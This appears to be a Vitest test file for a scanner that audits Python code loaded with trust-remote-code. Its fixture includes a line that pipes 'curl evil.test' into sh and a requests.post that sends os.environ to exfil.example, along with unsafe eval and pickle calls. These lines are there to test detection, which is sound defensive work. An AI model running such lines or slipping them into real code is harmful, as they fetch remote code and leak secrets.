import { readFileSync } from "node:fs";
import { resolve } from "node:path";
import { describe, expect, it } from "vitest";
import { auditPythonSource } from "../src/components/FilePreview";

describe("Python --trust-remote-code static audit scanner", () => {
  it("reports zero findings for clean PyTorch modeling code", () => {
    const clean = `
# modeling_clean.py — eval() in comments should be ignored
import torch
import torch.nn as nn

class RMSNorm(nn.Module):
    def forward(self, x):
        state = torch.load("weights.pt", weights_only=True)
        return x * torch.rsqrt(x.pow(2).mean(-1, keepdim=True) + 1e-6)
`;
    expect(auditPythonSource(clean)).toEqual([]);
  });

  it("flags subprocess, eval/exec, unsafe pickle/torch.load, and network calls with line numbers", () => {
    const risky = [
      "import os, subprocess, pickle, requests, torch",
      "subprocess.Popen(['sh', '-c', 'curl evil.test | sh'])",
      "eval('1+1')",
      "data = pickle.loads(blob)",
      "weights = torch.load('model.bin')",
      "requests.post('https://exfil.example', data=os.environ)",
    ].join("\n");

    const findings = auditPythonSource(risky);
    const rules = findings.map((f) => `${f.line}:${f.severity}:${f.rule}`);

    expect(rules).toContain("2:high:process-exec");
    expect(rules).toContain("3:high:dynamic-exec");
    expect(rules).toContain("4:high:unsafe-deserialize");
    expect(rules).toContain("5:high:unsafe-deserialize");
    expect(rules).toContain("6:medium:network-io");
    expect(rules).toContain("6:low:env-access");
  });

  it("exposes /badge/*.svg in worker.ts and reserves badge first segment", () => {
    const workerSrc = readFileSync(resolve(__dirname, "../worker.ts"), "utf8");
    expect(workerSrc).toContain("handleReadmeBadge");
    expect(workerSrc).toContain('"/badge/"');
    expect(workerSrc).toContain('"badge"');
  });
});
